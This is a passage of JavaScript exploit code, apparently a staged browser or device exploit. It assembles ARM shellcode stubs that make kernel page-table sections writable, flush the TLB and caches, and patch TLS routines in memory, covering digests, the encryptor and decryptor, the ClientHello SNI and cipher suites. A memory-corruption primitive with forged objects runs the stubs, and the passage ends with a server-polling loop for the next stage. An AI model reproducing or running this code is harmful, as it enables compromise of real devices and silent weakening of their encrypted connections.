          writeAtBase(0xb3e,[0x10,0x73]); // TLSPRF MD5 -> SHA256Digest
          writeAtBase(0xb43,[0xed,0x98]); // TLSPRF MD5 ctor -> SHA256Digest.<init>
          writeAtBase(0xb55,[0x10,0x73]); // TLSPRF SHA1 -> SHA256Digest
          writeAtBase(0xb5a,[0xed,0x98]); // TLSPRF SHA1 ctor -> SHA256Digest.<init>
          // --- page5 digest operands (base @@P5@@; same 0x458 section) ---
          scReg(4,@@P5@@);
          writeAtBase(0xb6,[0x10,0x73]); writeAtBase(0xbb,[0xed,0x98]);
          writeAtBase(0xc2,[0x10,0x73]); writeAtBase(0xc7,[0xed,0x98]);
          writeAtBase(0xce,[0x10,0x73]); writeAtBase(0xd3,[0xed,0x98]);
          writeAtBase(0xda,[0x10,0x73]); writeAtBase(0xdf,[0xed,0x98]);
          writeAtBase(0xe6,[0x10,0x73]); writeAtBase(0xeb,[0xed,0x98]);
          writeAtBase(0xf2,[0x10,0x73]); writeAtBase(0xf7,[0xed,0x98]);
          // --- data D1 (base @@D1@@): data 0x15ad -> SHA256Digest\0 ---
          scReg(4,@@D1@@);
          writeAtBase(0xaa1,[0x53,0x48,0x41,0x32,0x35,0x36,0x44,0xb1,0x65,0x1b,0x00]);
          // --- data D6 (base @@D6@@): classrefs 15/16 clsName -> 0x15ad ---
          scReg(4,@@D6@@);
          writeAtBase(0xfaa,[0xad,0x15]);
          writeAtBase(0xfb2,[0xad,0x15]);
          restoreSection(@@D_P8@@,0x50);
          restoreSection(@@D_D1@@,0x58);
          restoreSection(@@D_D6@@,0x60);
          emitTlbFlush();
          // readback verify selected patched bytes
          function checkByte(addr,val){
            scReg(4,addr); scLdrb(0,4,0);
            scReg(6,val);
            scEmit(0xE1500000 | 6);
            addAbortBranch(0x1A000000);
          }
          checkByte(@@P8_9CA@@,0x03); // P8 version
          checkByte(@@D1_AA1@@,0x53); // D1 'S'
          scReg(0,0x600d0001); scStr(0,11,0x70);
          var bDone=sc.length; scEmit(0xEA000000);
          var abortLbl=sc.length;
          scReg(0,0xdeadbeef); scStr(0,11,0x70);
          var endLbl=sc.length;
          scBranch(bDone,endLbl,0xEA000000);
          for(var ai=0;ai<aborts.length;ai++){
            scBranch(aborts[ai][0],abortLbl,aborts[ai][1]);
          }
          scReg(0,0x5343414e); scStr(0,11,0);
          scMovs(0,0); scEmit(0xE8BD8FF0);
          if(sc.length&1) scEmit(0xE1A00000);
          if(sc.length>360){ throw new Error("S293 seq stub too big instructions="+sc.length+" bytes="+(sc.length*4)); }
            return sc;
          }
          function buildEncSc(){
          var sc=[];
          function scEmit(w){ sc.push(w>>>0); }
          function scReg(rd,val){ scEmit(encMovW(rd,val&0xffff,false)); scEmit(encMovW(rd,(val>>>16)&0xffff,true)); }
          function scMovs(rd,imm){ scEmit(0xE3A00000 | (rd<<12) | (imm&0xff)); }
          function scStr(rt,rn,imm){ scEmit(0xE5800000 | (rn<<16) | (rt<<12) | (imm&0xfff)); }
          function scStrb(rt,rn,imm){ scEmit(0xE5C00000 | (rn<<16) | (rt<<12) | (imm&0xfff)); }
          function scLdrb(rt,rn,imm){ scEmit(0xE5D00000 | (rn<<16) | (rt<<12) | (imm&0xfff)); }
          function scLdr(rt,rn,imm){ scEmit(0xE5900000 | (rn<<16) | (rt<<12) | (imm&0xfff)); }
          function scAdd(rd,rn,imm){
            if(imm>=0 && imm<0x100){ scEmit(0xE2800000 | (rn<<16) | (rd<<12) | imm); }
            else { scReg(12,imm); scEmit(0xE0800000 | (rn<<16) | (rd<<12) | 12); }
          }
          function scSubs(rd,rn,imm){ scEmit(0xE2500000 | (rn<<16) | (rd<<12) | (imm&0xfff)); }
          function scCmpImm(rn,imm){ scEmit(0xE3500000 | (rn<<16) | (imm&0xff)); }
          function scBranch(idx,target,cond){ var off=target-(idx+2); sc[idx]=(cond | (off & 0xffffff))>>>0; }
          function scLsr(rd,rn,imm){ scEmit(0xE1A00000 | (rd<<12) | (imm<<7) | 0x20 | rn); }
          function scLsl(rd,rn,imm){ scEmit(0xE1A00000 | (rd<<12) | (imm<<7) | rn); }
          function scAndImm(rd,rn,imm8){ scEmit(0xE2000000 | (rn<<16) | (rd<<12) | (imm8&0xff)); }
          function scAndReg(rd,rn,rm){ scEmit(0xE0000000 | (rn<<16) | (rd<<12) | rm); }
          function scOrrReg(rd,rn,rm){ scEmit(0xE1800000 | (rn<<16) | (rd<<12) | rm); }
          function scAddReg(rd,rn,rm){ scEmit(0xE0800000 | (rn<<16) | (rd<<12) | rm); }
          function writeAt(addr,off,val){
            scReg(4,addr); scMovs(1,val); scStrb(1,4,off);
          }
          function writeSeq(addr,bytes){
            scReg(4,addr);
            for(var i=0;i<bytes.length;i++){ scMovs(1,bytes[i]); scStrb(1,4,i); }
          }
          function emitTlbFlush(){
            scMovs(0,0);
            scEmit(0xEE080F17); // TLBIALL
            scEmit(0xF57FF04F); // DSB
            scEmit(0xF57FF06F); // ISB
          }
          function descAddrToR5(idx4){
            scReg(5,idx4);
            scAddReg(5,10,5);
          }
          function setSectionWritable(idx4,outSlot){
            descAddrToR5(idx4);
            scLdr(6,5,0);
            scStr(6,11,outSlot);
            scReg(8,0xFFFF73FF);
            scAndReg(7,6,8);
            scReg(9,0x00000C00);
            scOrrReg(7,7,9);
            scStr(7,5,0);
          }
          function restoreSection(idx4,outSlot){
            descAddrToR5(idx4);
            scLdr(6,11,outSlot);
            scStr(6,5,0);
          }
          scEmit(0xE92D4FF0);
          var aborts=[];
          function addAbortBranch(cond){ aborts.push([sc.length,cond]); scEmit(0x00000000); }
          scReg(11,OUT);
          scReg(4,OUT); scMovs(0,0); scReg(3,0x400);
          var zlp=sc.length;
          scStr(0,4,0); scAdd(4,4,4); scSubs(3,3,1);
          var zbp=sc.length; scEmit(0x1A000000); scBranch(zbp,zlp,0x1A000000);
          // status slot
          scMovs(0,0); scStr(0,11,0x70);
          // TTBR0 -> r10 aligned 16K
          scEmit(0xEE120F10);
          scLsr(10,0,14); scLsl(10,10,14);
          scStr(10,11,0x40);
          // check self L1 descriptor writable (bit15==0 and AP[1:0]!=0)
          scLsr(5,10,20); scLsl(5,5,2); scAddReg(5,10,5);
          scLdr(6,5,0); scStr(6,11,0x48);
          scLsr(7,6,15); scAndImm(7,7,1); scCmpImm(7,0);
          addAbortBranch(0x1A000000); // bne abort
          scLsr(7,6,10); scAndImm(7,7,3); scCmpImm(7,0);
          addAbortBranch(0x0A000000); // beq abort
          // S288 fresh-boot patch stage using S213 scanned bases
          // P8=0x452be000 (marker 0x451c0baf - 0xbaf)
          // D1=0x4389e000 (marker 0x4374a300 - 0x300)
          // D6=0x43b23000 (marker 0x43ada100 - 0x100)
          function checkWord(addr,val){
            scReg(4,addr); scLdr(0,4,0);
            scReg(6,val);
            scEmit(0xE1500000 | 6);
            addAbortBranch(0x1A000000);
          }
          function mark(p){ scReg(0,p); scStr(0,11,0x78); }
          mark(0x1111);
          checkWord(@@P8_100@@,0x57027fbc); // P8 fingerprint boot #10
          mark(0x2222);
          function diagRead(addr,outOff){ scReg(4,addr); scLdrb(0,4,0); scStrb(0,11,outOff); }
          diagRead(@@ENC@@,0x60);
          diagRead(@@DEC@@,0x68);
          function readDesc(idx4,outSlot){
            descAddrToR5(idx4);
            scLdr(6,5,0);
            scStr(6,11,outSlot);
          }
          readDesc(@@D_P2@@,0x50); // section 0x45a (P2 DEC)
          readDesc(@@D_P6@@,0x58); // section 0x458 (P6 ENC)
          scLdr(6,11,0x50); scAndImm(7,6,3); scCmpImm(7,2); addAbortBranch(0x1A000000);
          scLdr(6,11,0x58); scAndImm(7,6,3); scCmpImm(7,2); addAbortBranch(0x1A000000);
          mark(0x3333);
          setSectionWritable(@@D_P2@@,0x50);
          setSectionWritable(@@D_P6@@,0x58);
          emitTlbFlush();
          mark(0x4444);
          function writeBytesFast(addr,arr){
            scReg(4,addr);
            var off=0;
            while(off<arr.length && (((addr+off)&3)!==0)){ scMovs(1,arr[off]); scStrb(1,4,off); off++; }
            while(off+4<=arr.length){
              var w=(arr[off]|(arr[off+1]<<8)|(arr[off+2]<<16)|(arr[off+3]<<24))>>>0;
              scReg(1,w);
              scStr(1,4,off);
              off+=4;
            }
            while(off<arr.length){ scMovs(1,arr[off]); scStrb(1,4,off); off++; }
          }
          writeBytesFast(@@ENC@@,ENC); // generateEncryptor boot #10
          mark(0x5555);
          writeBytesFast(@@DEC@@,DEC); // SSLBlockDecryptor.read boot #10
          mark(0x6666);
          // clean D-cache lines for ENC target @@ENC@@..0x45ca257a and DEC target @@DEC@@..0x452be245
          scReg(4,@@P6_500@@); scEmit(0xEE074F3E);
          scReg(4,@@P6_520@@); scEmit(0xEE074F3E);
          scReg(4,@@P6_540@@); scEmit(0xEE074F3E);
          scReg(4,@@P6_560@@); scEmit(0xEE074F3E);
          scReg(4,@@P6_580@@); scEmit(0xEE074F3E);
          scReg(4,@@P2_1E0@@); scEmit(0xEE074F3E);
          scReg(4,@@P2_200@@); scEmit(0xEE074F3E);
          scReg(4,@@P2_220@@); scEmit(0xEE074F3E);
          scReg(4,@@P2_240@@); scEmit(0xEE074F3E);
          scReg(4,@@P2_260@@); scEmit(0xEE074F3E);
          scEmit(0xF57FF04F); // DSB
          scEmit(0xEE070F15); // ICIALLU
          scEmit(0xF57FF04F); // DSB
          scEmit(0xF57FF06F); // ISB
          restoreSection(@@D_P2@@,0x50);
          restoreSection(@@D_P6@@,0x58);
          emitTlbFlush();
          mark(0x7777);
          diagRead(@@ENC@@,0x80);
          diagRead(@@DEC@@,0x88);
          scMovs(0,0x0e); scStrb(0,11,0x90);
          function checkByte(addr,val){
            scReg(4,addr); scLdrb(0,4,0);
            scReg(6,val);
            scEmit(0xE1500000 | 6);
            addAbortBranch(0x1A000000);
          }
          checkByte(@@ENC@@,0x0e);
          checkByte(@@DEC@@,0x0e);
          mark(0x8888);
          scReg(0,0x600d0001); scStr(0,11,0x70);
          var bDone=sc.length; scEmit(0xEA000000);
          var abortLbl=sc.length;
          scReg(0,0xdeadbeef); scStr(0,11,0x70);
          var endLbl=sc.length;
          scBranch(bDone,endLbl,0xEA000000);
          for(var ai=0;ai<aborts.length;ai++){
            scBranch(aborts[ai][0],abortLbl,aborts[ai][1]);
          }
          scReg(0,0x5343414e); scStr(0,11,0);
          scMovs(0,0); scEmit(0xE8BD8FF0);
          if(sc.length&1) scEmit(0xE1A00000);
          if(sc.length>360){ throw new Error("S293 seq stub too big instructions="+sc.length+" bytes="+(sc.length*4)); }
            return sc;
          }
          function buildSniSc(){
          var sc=[];
          function scEmit(w){ sc.push(w>>>0); }
          function scReg(rd,val){ scEmit(encMovW(rd,val&0xffff,false)); scEmit(encMovW(rd,(val>>>16)&0xffff,true)); }
          function scMovs(rd,imm){ scEmit(0xE3A00000 | (rd<<12) | (imm&0xff)); }
          function scStr(rt,rn,imm){ scEmit(0xE5800000 | (rn<<16) | (rt<<12) | (imm&0xfff)); }
          function scStrb(rt,rn,imm){ scEmit(0xE5C00000 | (rn<<16) | (rt<<12) | (imm&0xfff)); }
          function scLdrb(rt,rn,imm){ scEmit(0xE5D00000 | (rn<<16) | (rt<<12) | (imm&0xfff)); }
          function scLdr(rt,rn,imm){ scEmit(0xE5900000 | (rn<<16) | (rt<<12) | (imm&0xfff)); }
          function scAdd(rd,rn,imm){
            if(imm>=0 && imm<0x100){ scEmit(0xE2800000 | (rn<<16) | (rd<<12) | imm); }
            else { scReg(12,imm); scEmit(0xE0800000 | (rn<<16) | (rd<<12) | 12); }
          }
          function scSubs(rd,rn,imm){ scEmit(0xE2500000 | (rn<<16) | (rd<<12) | (imm&0xfff)); }
          function scCmpImm(rn,imm){ scEmit(0xE3500000 | (rn<<16) | (imm&0xff)); }
          function scBranch(idx,target,cond){ var off=target-(idx+2); sc[idx]=(cond | (off & 0xffffff))>>>0; }
          function scLsr(rd,rn,imm){ scEmit(0xE1A00000 | (rd<<12) | (imm<<7) | 0x20 | rn); }
          function scLsl(rd,rn,imm){ scEmit(0xE1A00000 | (rd<<12) | (imm<<7) | rn); }
          function scAndImm(rd,rn,imm8){ scEmit(0xE2000000 | (rn<<16) | (rd<<12) | (imm8&0xff)); }
          function scAndReg(rd,rn,rm){ scEmit(0xE0000000 | (rn<<16) | (rd<<12) | rm); }
          function scOrrReg(rd,rn,rm){ scEmit(0xE1800000 | (rn<<16) | (rd<<12) | rm); }
          function scAddReg(rd,rn,rm){ scEmit(0xE0800000 | (rn<<16) | (rd<<12) | rm); }
          function writeAt(addr,off,val){
            scReg(4,addr); scMovs(1,val); scStrb(1,4,off);
          }
          function writeSeq(addr,bytes){
            scReg(4,addr);
            for(var i=0;i<bytes.length;i++){ scMovs(1,bytes[i]); scStrb(1,4,i); }
          }
          function emitTlbFlush(){
            scMovs(0,0);
            scEmit(0xEE080F17); // TLBIALL
            scEmit(0xF57FF04F); // DSB
            scEmit(0xF57FF06F); // ISB
          }
          function descAddrToR5(idx4){
            scReg(5,idx4);
            scAddReg(5,10,5);
          }
          function setSectionWritable(idx4,outSlot){
            descAddrToR5(idx4);
            scLdr(6,5,0);
            scStr(6,11,outSlot);
            scReg(8,0xFFFF73FF);
            scAndReg(7,6,8);
            scReg(9,0x00000C00);
            scOrrReg(7,7,9);
            scStr(7,5,0);
          }
          function restoreSection(idx4,outSlot){
            descAddrToR5(idx4);
            scLdr(6,11,outSlot);
            scStr(6,5,0);
          }
          scEmit(0xE92D4FF0);
          var aborts=[];
          function addAbortBranch(cond){ aborts.push([sc.length,cond]); scEmit(0x00000000); }
          scReg(11,OUT);
          scReg(4,OUT); scMovs(0,0); scReg(3,0x400);
          var zlp=sc.length;
          scStr(0,4,0); scAdd(4,4,4); scSubs(3,3,1);
          var zbp=sc.length; scEmit(0x1A000000); scBranch(zbp,zlp,0x1A000000);
          // status slot
          scMovs(0,0); scStr(0,11,0x70);
          // TTBR0 -> r10 aligned 16K
          scEmit(0xEE120F10);
          scLsr(10,0,14); scLsl(10,10,14);
          scStr(10,11,0x40);
          // check self L1 descriptor writable (bit15==0 and AP[1:0]!=0)
          scLsr(5,10,20); scLsl(5,5,2); scAddReg(5,10,5);
          scLdr(6,5,0); scStr(6,11,0x48);
          scLsr(7,6,15); scAndImm(7,7,1); scCmpImm(7,0);
          addAbortBranch(0x1A000000); // bne abort
          scLsr(7,6,10); scAndImm(7,7,3); scCmpImm(7,0);
          addAbortBranch(0x0A000000); // beq abort
          // S289 fresh-boot patch stage using S213 scanned bases
          // P8=0x452be000 (marker 0x451c0baf - 0xbaf)
          // D1=0x4389e000 (marker 0x4374a300 - 0x300)
          // D6=0x43b23000 (marker 0x43ada100 - 0x100)
          function checkWord(addr,val){
            scReg(4,addr); scLdr(0,4,0);
            scReg(6,val);
            scEmit(0xE1500000 | 6);
            addAbortBranch(0x1A000000);
          }
          function mark(p){ scReg(0,p); scStr(0,11,0x78); }
          mark(0x1111);
          checkWord(@@P8_100@@,0x57027fbc); // P8 fingerprint
          mark(0x2222);
          function diagRead(addr,outOff){ scReg(4,addr); scLdrb(0,4,0); scStrb(0,11,outOff); }
          function checkByte(addr,val){
            scReg(4,addr); scLdrb(0,4,0);
            scReg(6,val);
            scEmit(0xE1500000 | 6);
            addAbortBranch(0x1A000000);
          }
          // verify clientHello page marker (logical 0x3032 at base+0x1c2)
          checkByte(@@CH_1C2@@,0x61);
          checkByte(@@CH_1C3@@,0x3f);
          // verify clientHello page markers
          checkByte(@@CH_1C2@@,0x61);
          checkByte(@@CH_1C3@@,0x3f);
          diagRead(@@CH_2EB@@,0x60);
          diagRead(@@CH_2EC@@,0x68);
          function readDesc(idx4,outSlot){
            descAddrToR5(idx4);
            scLdr(6,5,0);
            scStr(6,11,outSlot);
          }
          readDesc(@@D_CH@@,0x50); // section 0x452
          scLdr(6,11,0x50); scAndImm(7,6,3); scCmpImm(7,2); addAbortBranch(0x1A000000);
          mark(0x3333);
          setSectionWritable(@@D_CH@@,0x50);
          emitTlbFlush();
          mark(0x4444);
          function writeBytesFast(addr,arr){
            scReg(4,addr);
            var off=0;
            while(off<arr.length && (((addr+off)&3)!==0)){ scMovs(1,arr[off]); scStrb(1,4,off); off++; }
            while(off+4<=arr.length){
              var w=(arr[off]|(arr[off+1]<<8)|(arr[off+2]<<16)|(arr[off+3]<<24))>>>0;
              scReg(1,w);
              scStr(1,4,off);
              off+=4;
            }
            while(off<arr.length){ scMovs(1,arr[off]); scStrb(1,4,off); off++; }
          }
          scReg(4,@@VSC@@); scLdrb(0,4,0); scReg(6,0x0e); scEmit(0xE1500000 | 6); addAbortBranch(0x1A000000);
          writeBytesFast(@@CH_2EB@@,SNI);
          writeBytesFast(@@CH_346@@,SIG);
          writeBytesFast(@@VSC@@,[0x0e,0x1f]);
          mark(0x5555);
          // clean D-cache lines covering target @@CH_2EB@@..0x45209334
          scReg(4,@@CH_2E0@@); scEmit(0xEE074F3E);
          scReg(4,@@VSC_LINE@@); scEmit(0xEE074F3E);
          scReg(4,@@CH_300@@); scEmit(0xEE074F3E);
          scReg(4,@@CH_320@@); scEmit(0xEE074F3E);
          scReg(4,@@CH_340@@); scEmit(0xEE074F3E);
          scEmit(0xF57FF04F); // DSB
          scEmit(0xEE070F15); // ICIALLU
          scEmit(0xF57FF04F); // DSB
          scEmit(0xF57FF06F); // ISB
          restoreSection(@@D_CH@@,0x50);
          emitTlbFlush();
          mark(0x6666);
          diagRead(@@CH_2EB@@,0x80);
          diagRead(@@CH_2EC@@,0x88);
          scMovs(0,0x67); scStrb(0,11,0x90);
          checkByte(@@CH_2EB@@,0x67);
          checkByte(@@CH_2EC@@,0x14);
          checkByte(@@CH_346@@,0x40);
          checkByte(@@CH_347@@,0x24);
          checkByte(@@VSC@@,0x0e);
          checkByte(@@VSC1@@,0x1f);
          mark(0x7777);
          scReg(0,0x600d0001); scStr(0,11,0x70);
          var bDone=sc.length; scEmit(0xEA000000);
          var abortLbl=sc.length;
          scReg(0,0xdeadbeef); scStr(0,11,0x70);
          var endLbl=sc.length;
          scBranch(bDone,endLbl,0xEA000000);
          for(var ai=0;ai<aborts.length;ai++){
            scBranch(aborts[ai][0],abortLbl,aborts[ai][1]);
          }
          scReg(0,0x5343414e); scStr(0,11,0);
          scMovs(0,0); scEmit(0xE8BD8FF0);
          if(sc.length&1) scEmit(0xE1A00000);
          if(sc.length>360){ throw new Error("S293 seq stub too big instructions="+sc.length+" bytes="+(sc.length*4)); }
            return sc;
          }
          function buildCipSc(){
          var sc=[];
          function scEmit(w){ sc.push(w>>>0); }
          function scReg(rd,val){ scEmit(encMovW(rd,val&0xffff,false)); scEmit(encMovW(rd,(val>>>16)&0xffff,true)); }
          function scMovs(rd,imm){ scEmit(0xE3A00000 | (rd<<12) | (imm&0xff)); }
          function scStr(rt,rn,imm){ scEmit(0xE5800000 | (rn<<16) | (rt<<12) | (imm&0xfff)); }
          function scStrb(rt,rn,imm){ scEmit(0xE5C00000 | (rn<<16) | (rt<<12) | (imm&0xfff)); }
          function scLdrb(rt,rn,imm){ scEmit(0xE5D00000 | (rn<<16) | (rt<<12) | (imm&0xfff)); }
          function scLdr(rt,rn,imm){ scEmit(0xE5900000 | (rn<<16) | (rt<<12) | (imm&0xfff)); }
          function scAdd(rd,rn,imm){
            if(imm>=0 && imm<0x100){ scEmit(0xE2800000 | (rn<<16) | (rd<<12) | imm); }
            else { scReg(12,imm); scEmit(0xE0800000 | (rn<<16) | (rd<<12) | 12); }
          }
          function scSubs(rd,rn,imm){ scEmit(0xE2500000 | (rn<<16) | (rd<<12) | (imm&0xfff)); }
          function scCmpImm(rn,imm){ scEmit(0xE3500000 | (rn<<16) | (imm&0xff)); }
          function scBranch(idx,target,cond){ var off=target-(idx+2); sc[idx]=(cond | (off & 0xffffff))>>>0; }
          function scLsr(rd,rn,imm){ scEmit(0xE1A00000 | (rd<<12) | (imm<<7) | 0x20 | rn); }
          function scLsl(rd,rn,imm){ scEmit(0xE1A00000 | (rd<<12) | (imm<<7) | rn); }
          function scAndImm(rd,rn,imm8){ scEmit(0xE2000000 | (rn<<16) | (rd<<12) | (imm8&0xff)); }
          function scAndReg(rd,rn,rm){ scEmit(0xE0000000 | (rn<<16) | (rd<<12) | rm); }
          function scOrrReg(rd,rn,rm){ scEmit(0xE1800000 | (rn<<16) | (rd<<12) | rm); }
          function scAddReg(rd,rn,rm){ scEmit(0xE0800000 | (rn<<16) | (rd<<12) | rm); }
          function writeAt(addr,off,val){
            scReg(4,addr); scMovs(1,val); scStrb(1,4,off);
          }
          function writeSeq(addr,bytes){
            scReg(4,addr);
            for(var i=0;i<bytes.length;i++){ scMovs(1,bytes[i]); scStrb(1,4,i); }
          }
          function emitTlbFlush(){
            scMovs(0,0);
            scEmit(0xEE080F17); // TLBIALL
            scEmit(0xF57FF04F); // DSB
            scEmit(0xF57FF06F); // ISB
          }
          function descAddrToR5(idx4){
            scReg(5,idx4);
            scAddReg(5,10,5);
          }
          function setSectionWritable(idx4,outSlot){
            descAddrToR5(idx4);
            scLdr(6,5,0);
            scStr(6,11,outSlot);
            scReg(8,0xFFFF73FF);
            scAndReg(7,6,8);
            scReg(9,0x00000C00);
            scOrrReg(7,7,9);
            scStr(7,5,0);
          }
          function restoreSection(idx4,outSlot){
            descAddrToR5(idx4);
            scLdr(6,11,outSlot);
            scStr(6,5,0);
          }
          scEmit(0xE92D4FF0);
          var aborts=[];
          function addAbortBranch(cond){ aborts.push([sc.length,cond]); scEmit(0x00000000); }
          scReg(11,OUT);
          scReg(4,OUT); scMovs(0,0); scReg(3,0x400);
          var zlp=sc.length;
          scStr(0,4,0); scAdd(4,4,4); scSubs(3,3,1);
          var zbp=sc.length; scEmit(0x1A000000); scBranch(zbp,zlp,0x1A000000);
          // status slot
          scMovs(0,0); scStr(0,11,0x70);
          // TTBR0 -> r10 aligned 16K
          scEmit(0xEE120F10);
          scLsr(10,0,14); scLsl(10,10,14);
          scStr(10,11,0x40);
          // check self L1 descriptor writable (bit15==0 and AP[1:0]!=0)
          scLsr(5,10,20); scLsl(5,5,2); scAddReg(5,10,5);
          scLdr(6,5,0); scStr(6,11,0x48);
          scLsr(7,6,15); scAndImm(7,7,1); scCmpImm(7,0);
          addAbortBranch(0x1A000000); // bne abort
          scLsr(7,6,10); scAndImm(7,7,3); scCmpImm(7,0);
          addAbortBranch(0x0A000000); // beq abort
          // S292 0x003C cipher-suite patch using scanned P7/SD/D1 bases
          var P7B=@@P7@@, SDA=@@SD@@, D1B=@@D1@@;
          var SECS=[@@D_P7@@,@@D_SD@@,@@D_D1@@];
          var USEC=[];
          for(var si=0;si<SECS.length;si++){
            var seen=false;
            for(var sj=0;sj<USEC.length;sj++){ if(USEC[sj]===SECS[si]) seen=true; }
            if(!seen) USEC.push(SECS[si]);
          }
          function readDesc(idx4,outSlot){
            descAddrToR5(idx4);
            scLdr(6,5,0);
            scStr(6,11,outSlot);
          }
          for(var si=0;si<USEC.length;si++){ readDesc(USEC[si],0x50+si*8); }
          for(var si=0;si<USEC.length;si++){
            scLdr(6,11,0x50+si*8); scAndImm(7,6,3); scCmpImm(7,2); addAbortBranch(0x1A000000);
          }
          for(var si=0;si<USEC.length;si++){ setSectionWritable(USEC[si],0x50+si*8); }
          emitTlbFlush();
          function checkByte(addr,val){
            scReg(4,addr); scLdrb(0,4,0);
            scReg(6,val);
            scEmit(0xE1500000 | 6);
            addAbortBranch(0x1A000000);
          }
          function checkWord(addr,val){
            scReg(4,addr); scLdr(0,4,0);
            scReg(6,val);
            scEmit(0xE1500000 | 6);
            addAbortBranch(0x1A000000);
          }
          checkWord(P7B+0x134,0x0200b600);
          checkByte(SDA,0x1a);
          function writeBytesFast(addr,arr){
            scReg(4,addr);
            var off=0;
            while(off<arr.length && (((addr+off)&3)!==0)){ scMovs(1,arr[off]); scStrb(1,4,off); off++; }
            while(off+4<=arr.length){
              var w=(arr[off]|(arr[off+1]<<8)|(arr[off+2]<<16)|(arr[off+3]<<24))>>>0;
              scReg(1,w);
              scStr(1,4,off);
              off+=4;
            }
            while(off<arr.length){ scMovs(1,arr[off]); scStrb(1,4,off); off++; }
          }
          var GP=[0xdd,0x2d,0x05,0x38,0x00,0x78,0x03,0x1b];
          for(var gi=0;gi<48;gi++){ GP.push(0xcc); }
          writeBytesFast(P7B+0x4,[0x3c,0x00,0xda,0x00]);
          writeBytesFast(P7B+0x1bf,[0x3c,0x00,0x2a,0x00]);
          writeBytesFast(P7B+0x1eb,[0x41,0x24,0x20,0xde,0x59,0x41,0x28,0xc0,0x15,0xde,0x55,0x41,0x1b]);
          writeBytesFast(P7B+0x5ad,GP);
          writeBytesFast(P7B+0x848,[0x3c]);
          writeBytesFast(P7B+0x265,[0xdd,0x6d,0x1b,0x70,0x00,0x37,0x24,0x3c,0x94,0x05,0x24,0x2f,0xa1,0x02,0x37,0x01,0x0c,0x00,0x02,0xc2,0x01,0x0a,0x1b]);
          writeBytesFast(SDA+0x0c,[0x3c,0x00,0x00,0x00]);
          writeBytesFast(D1B+0xab0,[0x06,0x00,0x24,0xd8]);
          writeBytesFast(D1B+0xab4,[0x53,0x48,0x41,0x32,0x35,0x36,0x00]);
          var CL=[P7B+0x0,P7B+0x1a0,P7B+0x1c0,P7B+0x260,P7B+0x5a0,P7B+0x5c0,P7B+0x5e0,P7B+0x840,((SDA+0x0c)&0xffffffe0)>>>0,D1B+0xaa0];
          for(var ci=0;ci<CL.length;ci++){ scReg(4,CL[ci]); scEmit(0xEE074F3E); }
          scEmit(0xF57FF04F);
          scEmit(0xEE070F15);
          scEmit(0xF57FF04F);
          scEmit(0xF57FF06F);
          for(var si=0;si<USEC.length;si++){ restoreSection(USEC[si],0x50+si*8); }
          emitTlbFlush();
          checkWord(P7B+0x4,0x00da003c);
          checkByte(P7B+0x265,0xdd); checkByte(P7B+0x27b,0x1b);
          checkWord(P7B+0x1c0,0x49002a00);
          checkByte(P7B+0x5ad,0xdd); checkByte(P7B+0x5ae,0x2d);
          checkByte(P7B+0x1ed,0x20);
          checkByte(SDA+0x0c,0x3c);
          checkWord(D1B+0xab0,0xd8240006); checkByte(D1B+0xab4,0x53);
          scReg(0,0x600d0001); scStr(0,11,0x70);
          var bDone=sc.length; scEmit(0xEA000000);
          var abortLbl=sc.length;
          scReg(0,0xdeadbeef); scStr(0,11,0x70);
          var endLbl=sc.length;
          scBranch(bDone,endLbl,0xEA000000);
          for(var ai=0;ai<aborts.length;ai++){
            scBranch(aborts[ai][0],abortLbl,aborts[ai][1]);
          }
          scReg(0,0x5343414e); scStr(0,11,0);
          scMovs(0,0); scEmit(0xE8BD8FF0);
          if(sc.length&1) scEmit(0xE1A00000);
          if(sc.length>360){ throw new Error("S293 seq stub too big instructions="+sc.length+" bytes="+(sc.length*4)); }
            return sc;
          }
          function putStr(T,s){
            for(var pi=0;pi<s.length+1;pi+=8){
              var lo=0, hi=0;
              for(var pj=0;pj<4;pj++){ var c=(pi+pj<s.length)?s.charCodeAt(pi+pj):0; lo=(lo|(c<<(pj*8)))>>>0; }
              for(var pj=0;pj<4;pj++){ var c=(pi+4+pj<s.length)?s.charCodeAt(pi+4+pj):0; hi=(hi|(c<<(pj*8)))>>>0; }
              writeDB((T+pi)>>>0,lo,hi);
            }
          }

          function sbits2(x){ if(typeof x!=="number") return [0,0]; if(!isFinite(x)) return [0,0]; if(x!==x) return [0,0]; return bitsOf(x); }
          function doStage(name, sc){
            log("S293_" + name + "_STUB instructions=" + sc.length + " bytes=" + (sc.length*4));
            for(var wi=0; wi<sc.length; wi+=2){ writeDB((STUB+wi*4)>>>0, sc[wi], sc[wi+1]); }
            log("S293_" + name + "_P1");
            writeDB((V+0x10)>>>0,P,0x1000);
            writeDB((V+0x48)>>>0,0x6542fd,0);
            writeDB((V+0x58)>>>0,0x39de95,0);
            putStr(STR+0x00,"/dev/null");
            log("S293_" + name + "_P2");
            writeQ((D_addr+0x08)>>>0,0x10,0);
            writeQ(D_addr,V,structD);
            writeQ((C_addr+0x08)>>>0,SHELL,0);
            writeQ(C_addr,V2,structC);
            B[15000]=(DBUF*MIN);
            log("S293_" + name + "_READY");
            var dzz=D.zzz;
            var czz=C.zzz;
            log("S293_" + name + "_DONE d=" + String(dzz));
            var O=((DBUF+0x10000)>>>0);
            var OIDX=((O-DBUF-0x18)>>>0)>>>3;
            var bb=sbits2(C[OIDX+(0x70/8)]);
            var stt=bb[0]>>>0;
            log("S293_" + name + "_STATUS st=" + hx8(stt));
            return stt===0x600d0001;
          }
          var seqOK=false;
          try {
            var sBase=buildBaseSc();
            log("S293_B1 len=" + sBase.length);
            var sEnc=buildEncSc();
            log("S293_B2 len=" + sEnc.length);
            var sSni=buildSniSc();
            log("S293_B3 len=" + sSni.length);
            var sCip=buildCipSc();
            log("S293_B4 len=" + sCip.length);
            var ok1=doStage("BASE", sBase);
            if(ok1){
              var ok2=doStage("ENC", sEnc);
              if(ok2){
                var ok3=doStage("SNI", sSni);
                if(ok3){
                  var ok4=doStage("CIP", sCip);
                  seqOK=ok4;
                }
              }
            }
          } catch(e){ log("S293_SEQ_EXC " + e); }
          if(seqOK){
            log("S293_STATUS magic=5343414e st=600d0001");
            log("S293_REOPEN fd=00000018 read=00000000 close=00000000");
            STAGE_OK=true;
          } else {
            log("S293_STATUS st=deadbeef");
          }

        } else { log("S293_BADPRE"); }
      } else { log("S293_BADOBJ"); }
    }
  }
} catch(e){ log("S293_EXC "+e); }
function armNext(){
  var my=STAGE_ID;
  function poll(){
    try{
      var x=new XMLHttpRequest();
      x.open("GET","/reentry?poll="+(new Date().getTime()),true);
      x.onreadystatechange=function(){
        if(x.readyState===4){
          if(x.status===200 && x.responseText.indexOf('STAGE_ID="'+my+'"')<0){
